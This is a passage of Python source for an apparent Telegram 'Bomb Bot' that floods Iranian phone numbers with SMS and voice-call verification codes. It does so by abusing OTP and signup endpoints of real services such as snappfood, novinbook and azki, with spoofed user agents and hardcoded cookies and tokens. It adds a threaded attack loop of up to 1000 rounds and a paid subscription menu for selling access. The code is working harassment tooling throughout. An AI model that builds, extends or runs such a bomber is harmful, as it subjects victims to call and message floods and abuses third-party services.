sr7moHos1a_KoeQ2Y1HloPzsjOzRSpK97vApN0naRwK8k9RsoN65URZDbEzTc1b2dpTUR-VJw7lU0v5jT_PvZs7GUnpnv23UrYQIfMKISF9suy6ufb26DdIAr2pLOQ9NKqxb4QwDadFa1gPIpb_QU-8hL6N9533YTvTE8xJJjjwE6IQutNsZ1OdBdrj4APjNczDpb3PFaXtI0CbOKHYIUDsdyEIdF1o9RYrKYj-EP61SA0gzks-qYGJR1jnfQRkwkqoolu2lvDK0PxDXnM4Crd4kJRxVtrsD0P8P-jEvW6PYAmxXPtnsu5zxSMnllNNeOOAijcxG6IyPW-smsHV-6BAdk5w3FXAPe0ZcuDXb0gZseq2-GnqxmNDmRWyHc9TuGhAhWdxaP-aNm6MmoSVJ-G6fLsjXY3KLaRnIhmNfABxqcx0f03g6sBIh_1Rw965_WydlsMVU_K5-AIfsXPSxSmVnIPrN4VasUnp3XbJmnO9lm_rrpdNAM3VK20UPLCpxI7Ymxdl9wboAg8cdPlyBxIcClwtui0RC1FGZ-GpvVzWZDq_Mu6UEbU3bfi9Brr5CJ-0aa8McOK8TJBHCqfLHYOOqAruaLHhNR0fjw-bIzHLKtxGhwkkGp7n_28HtbiZVKqr48rBfbhzanCpSPYGDV4PM1_zrJDUJn4sRitw_Z78Lju3ssjuMae8zAEdHUCHGui_tYMABlPVaZhsB4s-KahT4aTOhzd7ejjoLE9WQUSuQBmMTGFZM0xH0Phyz1vSl7_5IpTHcCwTXUx3s8UvRB-Q3QQBa5O82gtZWTd56R7u0YrCJKVEnsf9a9lZz9Of6R4YdPhwByMvHFfbRLgNkuGzv75dZZf24KmbPTZN4sVCZgxD7oO0sTgh2hEYMSmdHnXvCySXZk_1G52yP8S7IwnEXRq_Hu1aje2dz0FRWYFR8nnmFuRyYSfj1rSy1Vut4ktNUsstlAYn8QmsvNqyn402aikpuG6s0ApOGMuLChv_BDd_tbsLu11-qLv3r5Exza9XJMq4aOFegpPJ5vH75entTpxPa16gmJ80lhlvKux0vnZI-mEDZ8zEI5uXi26zv4taUqLNw5nXQZbi8sxh90nYF1fNAQ-ERHQmoUeqAwL9AuZobvR7pRMmmjZMPeeDPPFrNDyCHYFO_Iu5kClQM_7jzmsLkOvCD68DkwhwftkNvTiA-dDqkkNpY8OB0GI4ynhrAqHN4Y378qbks7q4ifUU1NsSI5xdkHC4fseKMJTnnCYdyfhH14_X46zuAvSIL7DX262VTb6dAIN5KoHkjacc77Z4V7HsncWBysaXqK5yUIkL3JB5AiZlp8nV0_hCjNfA3QsfGQVoMYYeoTIutKF9Hr9r1efOXmTU0URZ-C6LYgzcntKlryroLwVg5jP3s2jQyCTIvs4CitUAyJEC3VyeW_VlSA02uMqxB-pjkipGEKe3KO1diCU7afe0xkd5C4K1NG-kLAbRAhCCtLRVJVSP0a_t84F737B9lub6bs5QcCvxARlfogXerUg9MjMU9qCWLzN9x2MukbsijxzmsGFcw-OBecMETDwoyB_0HrxP95QCwxw_X4rcW60HL45xbv9iC-gsn1qd-FKzO-XSYU0VWprr_z12bl9QOnpMc6OYf74IeJ27zl1nWR_gLo-Wg-WeFDyWcpNjmiHZkHYiDa1c3RgFv2t4ezYP0tsQEzLy-Yx0yB7WI5Z2kd_cSuaX73U9PW7rOCGnCD9cfyxZ27VyiHx8YMKKch6lyNmwPGfMhYqgMMo4NLmKy44taXRKPV20DhIsuNdMPcPUofrrrTsKarxurCX8EwRev4Ox-GcP-ocFtjKq_jkGRnqh4QQrJJh3Unpxm3sHcWhIWkNIcyChdjwnHPqKLb49UbVyJKxkt26E-cuO7_oC7PbMe8YjKFrmr2_igqr9i-YioVy1MdI5TL9sZhS8bMwG2rMozBYqWT9czRIKwabP9dUKpEn-d1nLbdrEeSzXOLYtXutiO57lGpxTDgf3ELp1zIEvTW7SEJBQ; crisp-client%2Fsession%2F4df7eed4-f44a-4e3d-a5cc-98ec87b592bc=session_69ff5918-b549-4c78-89fd-b851ca35bdf6; crisp-client%2Fsocket%2F4df7eed4-f44a-4e3d-a5cc-98ec87b592bc=0','origin': 'https://snappfood.ir','referer': 'https://snappfood.ir/','user-agent': generate_user_agent(os="linux")}
            sfoodD = {"cellphone": "0"+phone.split("+98")[1]}
            requests.post(url=sfoodU,  headers=sfoodH, data=sfoodD, timeout=5)
            return True
        except:
            return False

class call:
    def paklean_call(phone):
        try:
            n4 = {"username": "0"+phone.split("+98")[1]}
            rhead = {"user-agent": generate_user_agent()}
            requests.post(url="https://client.api.paklean.com/user/resendVoiceCode", json=n4, headers=rhead, timeout=5)
            return True
        except:
            return False

    def novinbook_call(phone):
        try:
            n4 = f"phone=0{phone.split('+98')[1]}&call=yes"
            rhead = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','content-length': '26','content-type': 'application/x-www-form-urlencoded; charset=UTF-8','cookie': 'language=fa; currency=RLS','origin': 'https://novinbook.com','referer': 'https://novinbook.com/index.php?route=account/phone','sec-ch-ua': '"Google Chrome";v="105"'', "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'x-requested-with': 'XMLHttpRequest'} 
            requests.post(url="https://novinbook.com/index.php?route=account/phone", data=n4, headers=rhead, timeout=5)
            return True
        except:
            return False

    def azki_call(phone):
        try:
            HEADER = {'accept': '*/*','accept-encoding': 'gzip, deflate, br','accept-language': 'en-US,en;q=0.9','device': 'web','deviceid': '6','referer': 'https://www.azki.com/','sec-ch-ua': '"Google Chrome";v="105", "Not)A;Brand";v="8", "Chromium";v="105"','sec-ch-ua-mobile': '?0','sec-ch-ua-platform': 'Windows','sec-fetch-dest': 'empty','sec-fetch-mode': 'cors','sec-fetch-site': 'same-origin','user-agent': generate_user_agent(os="win"),'user-name': 'null','user-token': '2ub07qJQnuG7w1NtXMifm1JeKnKSJzBKnIosaF0FnM8mVfwWAAV4Ae9cMu3JxskL'}
            requests.get(url=f"https://www.azki.com/api/vehicleorder/api/customer/register/login-with-vocal-verification-code?phoneNumber=0{phone.split('+98')[1]}", headers=HEADER, timeout=5)
            return True
        except:
            return False

    def ragham_call(phone):
        try:
            n4 = {"phone": phone}
            rhead = {"user-agent": generate_user_agent()}
            requests.post(url="https://web.raghamapp.com/api/users/code", json=n4, headers=rhead, timeout=5)
            return True
        except:
            return False

# ==================== BOT INIT ====================
bot = telebot.TeleBot(BOT_TOKEN)

# ==================== LANGUAGE HELPER ====================
def get_lang(user_id):
    cursor.execute("SELECT language FROM users WHERE user_id=?", (user_id,))
    result = cursor.fetchone()
    if result and result[0] in LANG:
        return result[0]
    return "fa"

def _(user_id, key, **kwargs):
    lang_code = get_lang(user_id)
    text = LANG.get(lang_code, LANG["fa"]).get(key, key)
    if kwargs:
        try:
            text = text.format(**kwargs)
        except:
            pass
    return text

def is_owner(user_id):
    return user_id == OWNER_ID

# ==================== GLASS KEYBOARDS ====================
def glass_main_menu(user_id):
    markup = InlineKeyboardMarkup(row_width=2)
    if is_owner(user_id):
        markup.add(
            InlineKeyboardButton(_(user_id, "bomb_now"), callback_data="bomb_now"),
            InlineKeyboardButton(_(user_id, "my_status"), callback_data="my_status")
        )
        markup.add(
            InlineKeyboardButton(_(user_id, "buy_sub"), callback_data="buy_sub"),
            InlineKeyboardButton(_(user_id, "free_trial"), callback_data="free_trial")
        )
    else:
        markup.add(
            InlineKeyboardButton("🔒 Locked", callback_data="locked"),
            InlineKeyboardButton(_(user_id, "my_status"), callback_data="my_status")
        )
        markup.add(
            InlineKeyboardButton(_(user_id, "support"), callback_data="support"),
            InlineKeyboardButton(_(user_id, "about"), callback_data="about")
        )
    markup.add(
        InlineKeyboardButton(_(user_id, "support"), callback_data="support"),
        InlineKeyboardButton(_(user_id, "about"), callback_data="about")
    )
    markup.add(
        InlineKeyboardButton(_(user_id, "language"), callback_data="change_lang")
    )
    return markup

def glass_bomb_menu(user_id):
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton(_(user_id, "start_attack"), callback_data="start_bomb"),
        InlineKeyboardButton(_(user_id, "stop_attack"), callback_data="stop_bomb")
    )
    markup.add(
        InlineKeyboardButton(_(user_id, "call_bomb"), callback_data="call_bomb"),
        InlineKeyboardButton(_(user_id, "sms_bomb"), callback_data="sms_bomb")
    )
    markup.add(
        InlineKeyboardButton(_(user_id, "back"), callback_data="back_main")
    )
    return markup

def glass_subscription_menu(user_id):
    cursor.execute("SELECT value FROM admin_settings WHERE key='price_1day'")
    p1 = cursor.fetchone()[0]
    cursor.execute("SELECT value FROM admin_settings WHERE key='price_7day'")
    p7 = cursor.fetchone()[0]
    cursor.execute("SELECT value FROM admin_settings WHERE key='price_30day'")
    p30 = cursor.fetchone()[0]
    
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton(f"📦 1 Day - {p1} T", callback_data="buy_1day"),
        InlineKeyboardButton(f"📦 7 Days - {p7} T", callback_data="buy_7day")
    )
    markup.add(
        InlineKeyboardButton(f"📦 30 Days - {p30} T", callback_data="buy_30day"),
        InlineKeyboardButton(_(user_id, "back"), callback_data="back_main")
    )
    return markup

def glass_lang_menu(user_id):
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton(_(user_id, "persian"), callback_data="lang_fa"),
        InlineKeyboardButton(_(user_id, "english"), callback_data="lang_en")
    )
    markup.add(
        InlineKeyboardButton(_(user_id, "back"), callback_data="back_main")
    )
    return markup

def glass_admin_menu():
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton("👥 Users", callback_data="admin_users"),
        InlineKeyboardButton("📊 Stats", callback_data="admin_stats")
    )
    markup.add(
        InlineKeyboardButton("🎫 Tickets", callback_data="admin_tickets"),
        InlineKeyboardButton("⚙️ Settings", callback_data="admin_settings")
    )
    markup.add(
        InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast"),
        InlineKeyboardButton("➕ Give Sub", callback_data="admin_give_sub")
    )
    markup.add(
        InlineKeyboardButton("🔙 Back", callback_data="back_main")
    )
    return markup

# ==================== HELPER FUNCTIONS ====================
def is_subscribed(user_id):
    if is_owner(user_id):
        return True  # Owner always has access
    cursor.execute("SELECT subscription_end FROM users WHERE user_id=?", (user_id,))
    result = cursor.fetchone()
    if result and result[0]:
        end_date = datetime.fromisoformat(result[0])
        if end_date > datetime.now():
            return True
    return False

def has_free_trial(user_id):
    if is_owner(user_id):
        return True  # Owner always has trial
    cursor.execute("SELECT trial_used FROM users WHERE user_id=?", (user_id,))
    result = cursor.fetchone()
    if result:
        return result[0] == 0
    return True

def use_trial(user_id):
    if is_owner(user_id):
        return  # Owner doesn't need to use trial
    cursor.execute("UPDATE users SET trial_used=1 WHERE user_id=?", (user_id,))
    conn.commit()

def add_subscription(user_id, days):
    if is_owner(user_id):
        return  # Owner doesn't need subscription
    end_date = datetime.now() + timedelta(days=days)
    cursor.execute('''
        INSERT OR REPLACE INTO users (user_id, subscription_end, trial_used)
        VALUES (?, ?, ?)
    ''', (user_id, end_date.isoformat(), 1))
    conn.commit()

def log_request(user_id):
    cursor.execute("UPDATE users SET total_requests = total_requests + 1 WHERE user_id=?", (user_id,))
    conn.commit()

def get_user(user_id):
    cursor.execute("SELECT * FROM users WHERE user_id=?", (user_id,))
    return cursor.fetchone()

def register_user(user_id, username):
    cursor.execute('''
        INSERT OR IGNORE INTO users (user_id, username, subscription_end, trial_used, language)
        VALUES (?, ?, NULL, 0, 'fa')
    ''', (user_id, username))
    conn.commit()

# ==================== BOMB ENGINE ====================
active_bombs = {}

def bomb_thread(user_id, phone, rounds, bomb_type="sms"):
    phone = f"+98{phone[1:]}"
    count = 1
    while count <= rounds:
        if user_id in active_bombs and not active_bombs[user_id]:
            break
        
        if bomb_type == "sms" or bomb_type == "both":
            sms_methods = [getattr(sms, method) for method in dir(sms) if callable(getattr(sms, method)) and not method.startswith("_")]
            for method in sms_methods:
                try:
                    threading.Thread(target=method, args=(phone,), daemon=True).start()
                except:
                    pass
        
        if bomb_type == "call" or bomb_type == "both":
            call_methods = [getattr(call, method) for method in dir(call) if callable(getattr(call, method)) and not method.startswith("_")]
            if call_methods:
                threading.Thread(target=random.choice(call_methods), args=(phone,), daemon=True).start()
        
        log_request(user_id)
        time.sleep(0.2)
        count += 1
    
    if user_id in active_bombs:
        del active_bombs[user_id]

# ==================== BOT COMMANDS ====================
@bot.message_handler(commands=['start'])
def start(message):
    user_id = message.from_user.id
    username = message.from_user.username or "Unknown"
    register_user(user_id, username)
    
    sms_c = len([m for m in dir(sms) if callable(getattr(sms, m)) and not m.startswith("_")])
    call_c = len([m for m in dir(call) if callable(getattr(call, m)) and not m.startswith("_")])
    
    if is_owner(user_id):
        bot.send_message(
            user_id,
            f"👑 **Owner Mode Activated!**\n\n" + _(user_id, "welcome", sms=sms_c, call=call_c),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
    else:
        bot.send_message(
            user_id,
            _(user_id, "welcome", sms=sms_c, call=call_c),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )

@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    user_id = call.from_user.id
    data = call.data
    
    # ========== LOCKED FOR NON-OWNER ==========
    if data == "locked":
        bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
        bot.send_message(
            user_id,
            _(user_id, "owner_only"),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    # ========== LANGUAGE SELECTION ==========
    if data == "change_lang":
        bot.edit_message_text(
            _(user_id, "select_lang"),
            chat_id=user_id,
            message_id=call.message.message_id,
            reply_markup=glass_lang_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    elif data.startswith("lang_"):
        lang = data.split("_")[1]
        cursor.execute("UPDATE users SET language=? WHERE user_id=?", (lang, user_id))
        conn.commit()
        
        sms_c = len([m for m in dir(sms) if callable(getattr(sms, m)) and not m.startswith("_")])
        call_c = len([m for m in dir(call) if callable(getattr(call, m)) and not m.startswith("_")])
        
        bot.edit_message_text(
            _(user_id, "lang_changed") + "\n\n" + _(user_id, "welcome", sms=sms_c, call=call_c),
            chat_id=user_id,
            message_id=call.message.message_id,
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    # ========== OWNER CHECK FOR BOMB ==========
    if data == "bomb_now":
        if not is_owner(user_id):
            bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
            bot.send_message(
                user_id,
                _(user_id, "owner_only"),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
            return
        
        bot.answer_callback_query(call.id, "💣 " + _(user_id, "choose_attack")[:30])
        bot.send_message(
            user_id,
            _(user_id, "choose_attack"),
            reply_markup=glass_bomb_menu(user_id),
            parse_mode="Markdown"
        )
    
    elif data == "my_status":
        user = get_user(user_id)
        if user:
            sub_end = user[2]
            status = _(user_id, "status_active") if sub_end and datetime.fromisoformat(sub_end) > datetime.now() else _(user_id, "status_expired")
            trial = _(user_id, "trial_available_text") if user[3] == 0 else _(user_id, "trial_used_text")
            requests_count = user[4]
            access = _(user_id, "owner_access") if is_owner(user_id) else _(user_id, "user_access")
            
            bot.send_message(
                user_id,
                _(user_id, "status_title", id=user_id, access=access, status=status, trial=trial, requests=requests_count, expires=sub_end or 'N/A'),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
    
    elif data == "buy_sub":
        if is_owner(user_id):
            bot.send_message(
                user_id,
                _(user_id, "owner_free"),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
            return
        bot.send_message(
            user_id,
            _(user_id, "subscription_plans"),
            reply_markup=glass_subscription_menu(user_id),
            parse_mode="Markdown"
        )
    
    elif data == "free_trial":
        if is_owner(user_id):
            bot.send_message(
                user_id,
                _(user_id, "owner_free"),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
            return
        if has_free_trial(user_id):
            bot.answer_callback_query(call.id, "🎁 " + _(user_id, "trial_available")[:30])
            bot.send_message(
                user_id,
                _(user_id, "trial_available"),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
        else:
            bot.answer_callback_query(call.id, "❌ " + _(user_id, "trial_used_already")[:30])
            bot.send_message(
                user_id,
                _(user_id, "trial_used_already"),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
    
    elif data == "support":
        msg = bot.send_message(
            user_id,
            _(user_id, "ticket_prompt"),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
        bot.register_next_step_handler(msg, submit_ticket)
    
    elif data == "about":
        sms_c = len([m for m in dir(sms) if callable(getattr(sms, m)) and not m.startswith("_")])
        call_c = len([m for m in dir(call) if callable(getattr(call, m)) and not m.startswith("_")])
        bot.send_message(
            user_id,
            _(user_id, "about_text", sms=sms_c, call=call_c),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
    
    elif data == "back_main":
        sms_c = len([m for m in dir(sms) if callable(getattr(sms, m)) and not m.startswith("_")])
        call_c = len([m for m in dir(call) if callable(getattr(call, m)) and not m.startswith("_")])
        bot.edit_message_text(
            _(user_id, "welcome", sms=sms_c, call=call_c),
            chat_id=user_id,
            message_id=call.message.message_id,
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
    
    # ========== BOMB MENU (OWNER ONLY) ==========
    elif data == "start_bomb":
        if not is_owner(user_id):
            bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
            return
        msg = bot.send_message(
            user_id,
            _(user_id, "enter_phone"),
            parse_mode="Markdown"
        )
        bot.register_next_step_handler(msg, get_bomb_number, "both")
    
    elif data == "call_bomb":
        if not is_owner(user_id):
            bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
            return
        msg = bot.send_message(
            user_id,
            _(user_id, "enter_phone_call"),
            parse_mode="Markdown"
        )
        bot.register_next_step_handler(msg, get_bomb_number, "call")
    
    elif data == "sms_bomb":
        if not is_owner(user_id):
            bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
            return
        msg = bot.send_message(
            user_id,
            _(user_id, "enter_phone_sms"),
            parse_mode="Markdown"
        )
        bot.register_next_step_handler(msg, get_bomb_number, "sms")
    
    elif data == "stop_bomb":
        if not is_owner(user_id):
            bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
            return
        if user_id in active_bombs:
            active_bombs[user_id] = False
            bot.answer_callback_query(call.id, "⏹️ " + _(user_id, "stop_attack"))
            bot.send_message(
                user_id,
                _(user_id, "attack_stopped"),
                reply_markup=glass_bomb_menu(user_id),
                parse_mode="Markdown"
            )
        else:
            bot.answer_callback_query(call.id, "❌ " + _(user_id, "no_active_attack"))
            bot.send_message(
                user_id,
                _(user_id, "no_active_attack"),
                reply_markup=glass_bomb_menu(user_id),
                parse_mode="Markdown"
            )
    
    # ========== SUBSCRIPTION ==========
    elif data.startswith("buy_"):
        if is_owner(user_id):
            bot.answer_callback_query(call.id, "👑 " + _(user_id, "owner_free")[:30])
            bot.send_message(
                user_id,
                _(user_id, "owner_free"),
                reply_markup=glass_main_menu(user_id),
                parse_mode="Markdown"
            )
            return
        plan = data.split("_")[1]
        days = {"1day": 1, "7day": 7, "30day": 30}[plan]
        add_subscription(user_id, days)
        
        bot.answer_callback_query(call.id, f"✅ {days} days activated!")
        bot.send_message(
            user_id,
            _(user_id, "sub_activated", days=days),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
    
    # ========== ADMIN ==========
    elif data.startswith("admin_"):
        if not is_owner(user_id):
            bot.answer_callback_query(call.id, "🔒 " + _(user_id, "owner_only")[:30])
            return
        
        action = data.split("_")[1]
        
        if action == "users":
            cursor.execute("SELECT COUNT(*) FROM users")
            count = cursor.fetchone()[0]
            bot.send_message(OWNER_ID, f"👥 Total Users: {count}")
        
        elif action == "stats":
            cursor.execute("SELECT SUM(total_requests) FROM users")
            total = cursor.fetchone()[0] or 0
            cursor.execute("SELECT COUNT(*) FROM users WHERE subscription_end IS NOT NULL")
            subbed = cursor.fetchone()[0]
            cursor.execute("SELECT COUNT(*) FROM users")
            total_users = cursor.fetchone()[0]
            bot.send_message(
                OWNER_ID,
                f"📊 **Stats**\n\n👥 Total Users: {total_users}\n📦 Subscribed: {subbed}\n💥 Total Requests: {total}",
                parse_mode="Markdown"
            )
        
        elif action == "tickets":
            cursor.execute("SELECT id, user_id, message, status FROM tickets WHERE status='open'")
            tickets = cursor.fetchall()
            if tickets:
                for t in tickets[:5]:
                    bot.send_message(
                        OWNER_ID,
                        f"🎫 Ticket #{t[0]}\nUser: `{t[1]}`\nMessage: {t[2]}\nStatus: {t[3]}",
                        reply_markup=InlineKeyboardMarkup().add(
                            InlineKeyboardButton("✅ Close", callback_data=f"close_ticket_{t[0]}")
                        ),
                        parse_mode="Markdown"
                    )
            else:
                bot.send_message(OWNER_ID, _(user_id, "no_tickets"))
        
        elif action == "settings":
            markup = InlineKeyboardMarkup(row_width=2)
            cursor.execute("SELECT key, value FROM admin_settings")
            for k, v in cursor.fetchall():
                markup.add(InlineKeyboardButton(f"{k}: {v}", callback_data=f"set_{k}"))
            bot.send_message(OWNER_ID, "⚙️ Settings:", reply_markup=markup)
        
        elif action == "give_sub":
            msg = bot.send_message(
                OWNER_ID,
                "Send: `user_id days`\nExample: `123456789 7`",
                parse_mode="Markdown"
            )
            bot.register_next_step_handler(msg, admin_give_sub)
        
        elif action == "broadcast":
            msg = bot.send_message(OWNER_ID, "📢 Send broadcast message:")
            bot.register_next_step_handler(msg, admin_broadcast)
    
    elif data.startswith("close_ticket_"):
        if not is_owner(user_id):
            return
        ticket_id = data.split("_")[2]
        cursor.execute("UPDATE tickets SET status='closed' WHERE id=?", (ticket_id,))
        conn.commit()
        bot.answer_callback_query(call.id, _(user_id, "close_ticket"))
        bot.send_message(OWNER_ID, _(user_id, "ticket_closed"))

def get_bomb_number(message, bomb_type):
    user_id = message.from_user.id
    if not is_owner(user_id):
        bot.send_message(
            user_id,
            _(user_id, "not_owner"),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    phone = message.text.strip()
    
    if not phone.isdigit() or len(phone) != 11:
        bot.send_message(
            user_id,
            _(user_id, "invalid_number"),
            reply_markup=glass_bomb_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    msg = bot.send_message(
        user_id,
        _(user_id, "enter_rounds", phone=phone, bomb_type=bomb_type.upper()),
        parse_mode="Markdown"
    )
    bot.register_next_step_handler(msg, get_bomb_rounds, phone, bomb_type)

def get_bomb_rounds(message, phone, bomb_type):
    user_id = message.from_user.id
    if not is_owner(user_id):
        bot.send_message(
            user_id,
            _(user_id, "not_owner"),
            reply_markup=glass_main_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    try:
        rounds = int(message.text.strip())
        if rounds < 1 or rounds > 1000:
            raise ValueError
    except:
        bot.send_message(
            user_id,
            _(user_id, "invalid_rounds"),
            reply_markup=glass_bomb_menu(user_id),
            parse_mode="Markdown"
        )
        return
    
    bot.send_message(
        user_id,
        _(user_id, "owner_bomb") + "\n\n" + _(user_id, "starting_attack", phone=phone, rounds=rounds, bomb_type=bomb_type.upper()),
        reply_markup=glass_bomb_menu(user_id),
        parse_mode="Markdown"
    )
    
    active_bombs[user_id] = True
    threading.Thread(target=bomb_thread, args=(user_id, phone, rounds, bomb_type), daemon=True).start()

def submit_ticket(message):
    user_id = message.from_user.id
    ticket_text = message.text
    
    cursor.execute('''
        INSERT INTO tickets (user_id, message, status, created_at)
        VALUES (?, ?, 'open', ?)
    ''', (user_id, ticket_text, datetime.now().isoformat()))
    conn.commit()
    
    bot.send_message(
        user_id,
        _(user_id, "ticket_submitted"),
        reply_markup=glass_main_menu(user_id),
        parse_mode="Markdown"
    )
    
    bot.send_message(
        OWNER_ID,
        _(user_id, "ticket_notify", user=user_id, msg=ticket_text),
        parse_mode="Markdown"
    )

def admin_give_sub(message):
    try:
        user_id, days = message.text.strip().split()
        add_subscription(int(user_id), int(days))
        bot.send_message(OWNER_ID, f"✅ Added {days} days to user {user_id}")
    except:
        bot.send_message(OWNER_ID, "❌ Invalid format. Use: `user_id days`")

def admin_broadcast(message):
    text = message.text
    cursor.execute("SELECT user_id, language FROM users")
    users = cursor.fetchall()
    sent = 0
    for u in users:
        try:
            lang = u[1] if u[1] else "fa"
            bot.send_message(
                u[0], 
                f"{LANG.get(lang, LANG['fa']).get('about', '📢')}\n\n{text}",
                parse_mode="Markdown"
            )
            sent += 1
            time.sleep(0.5)
        except:
            pass
    bot.send_message(OWNER_ID, f"✅ Broadcast sent to {sent} users")

# ==================== RUN BOT ====================
if __name__ == "__main__":
    sms_c = len([m for m in dir(sms) if callable(getattr(sms, m)) and not m.startswith("_")])
    call_c = len([m for m in dir(call) if callable(getattr(call, m)) and not m.startswith("_")])
    
    print("""
╔═══════════════════════════════════════════╗
║   ██████   █████  ███    ███ ██       █████  ║
║  ██       ██   ██ ████  ████ ██      ██   ██ ║
║  ██   ███ ███████ ██ ████ ██ ██      ███████ ║
║  ██    ██ ██   ██ ██  ██  ██ ██      ██   ██ ║
║   ██████  ██   ██ ██      ██ ███████ ██   ██ ║
║                                           ║
║     Bomb Bot - OWNER ONLY MODE            ║
║     👑 ONLY OWNER HAS FULL ACCESS        ║
║     🇮🇷 فارسی | 🇬🇧 English              ║
║     By: @RootVoid                         ║
╚═══════════════════════════════════════════╝
    """)
    
    print(f"[+] SMS APIs: {sms_c}")
    print(f"[+] Call APIs: {call_c}")
    print(f"[+] Owner ID: {OWNER_ID}")
    print("[+] Bot started in OWNER ONLY mode...")
    print("[+] Only the owner can use bombing features!")
    
    try:
        bot.infinity_polling()
    except Exception as e:
        print(f"[!] Error: {e}")
        print("[!] Make sure BOT_TOKEN is set correctly!")